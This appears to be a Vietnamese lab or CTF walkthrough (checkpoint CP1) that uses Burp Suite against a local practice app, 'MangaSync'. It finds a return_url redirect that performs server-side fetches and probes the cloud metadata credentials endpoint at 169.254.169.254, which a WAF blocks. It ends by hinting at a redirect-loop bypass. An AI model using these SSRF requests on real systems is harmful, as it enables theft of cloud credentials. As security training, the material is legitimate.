
---

# CP1: Phân tích Cơ chế Điều hướng và Xác định Điểm yếu Tiềm năng

## 1. Mục tiêu Kỹ thuật

Trong môi trường hạ tầng điện toán đám mây (Cloud Infrastructure), các thực thể như EC2 thường sở hữu một endpoint nội bộ gọi là **Instance Metadata Service (IMDS)**. Đây là đích đến quan trọng chứa các thông tin nhạy cảm về định danh và quyền hạn.

* **Endpoint mục tiêu:** `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
* **Mục tiêu của CP1:** Xác định một "entry point" trong ứng dụng MangaSync cho phép thực hiện điều hướng (Redirect) hoặc truy xuất tài nguyên từ xa thông qua tham số người dùng.

---

## 2. Các bước Thực hiện trên Burp Suite

### Bước 1: Thu thập thông tin (Reconnaissance)
1.  Kích hoạt **Burp Suite** và cấu hình trình duyệt đi qua Proxy.
2.  Thực hiện luồng đăng nhập thông thường trên giao diện MangaSync.
3.  Tại tab **Proxy -> HTTP History**, tìm kiếm các Request có chứa tham số điều hướng. 
    > **Phát hiện:** Endpoint `/auth/callback` sử dụng tham số `return_url` để chỉ định đích đến sau khi xác thực thành công.

```http
GET /auth/callback?return_url=/dashboard HTTP/1.1
Host: localhost:5003
```

### Bước 2: Kiểm chứng khả năng Điều hướng (Fuzzing Redirect)
1.  Chuyển Request trên sang tab **Repeater** (`Ctrl + R`).
2.  Thử nghiệm thay đổi `return_url` sang một đường dẫn nội bộ khác để kiểm tra tính hợp lệ của cơ chế điều hướng:

```http
GET /auth/callback?return_url=/health HTTP/1.1
```

* **Kết quả mong đợi:** Server trả về mã trạng thái `302 Found` hoặc `303 See Other` với Header `Location: /health`.

### Bước 3: Xác định Ranh giới Bảo mật (Security Boundary Testing)
Tiến hành thử nghiệm điều hướng ra một URL tuyệt đối (Absolute URL) để kiểm tra xem ứng dụng xử lý các yêu cầu ngoại vùng như thế nào:

```http
GET /auth/callback?return_url=https://example.com/ HTTP/1.1
```

* **Quan sát:** Nếu Server trả về nội dung của `example.com` thay vì chỉ chuyển hướng trình duyệt, điều này xác nhận ứng dụng đang thực hiện **Server-Side Fetch** (truy xuất dữ liệu từ phía máy chủ).

---

## 3. Kiểm tra Cơ chế Lọc (WAF Probe)

Cuối cùng, hãy thử truy cập trực tiếp vào địa chỉ nhạy cảm IMDS để xác định các biện pháp phòng vệ hiện có:

```http
GET /auth/callback?return_url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1
```

**Kết quả Phân tích:**
* **Phản hồi:** `{"error": "Forbidden", "reason": "WAF: Direct access to internal resources is not allowed"}`.
* **Kết luận:** Hệ thống đã triển khai một bộ lọc (WAF) dựa trên danh sách đen (Blacklist) để chặn các truy vấn trực tiếp đến IP `169.254.169.254`.

> [!NOTE]
> Việc xác nhận sự tồn tại của WAF là bước ngoặt quan trọng. Điều này cho thấy kẻ tấn công không thể sử dụng các kỹ thuật SSRF truyền thống mà cần một phương thức tinh vi hơn để "lách" qua bộ lọc này (ví dụ: Redirect Loop).

---

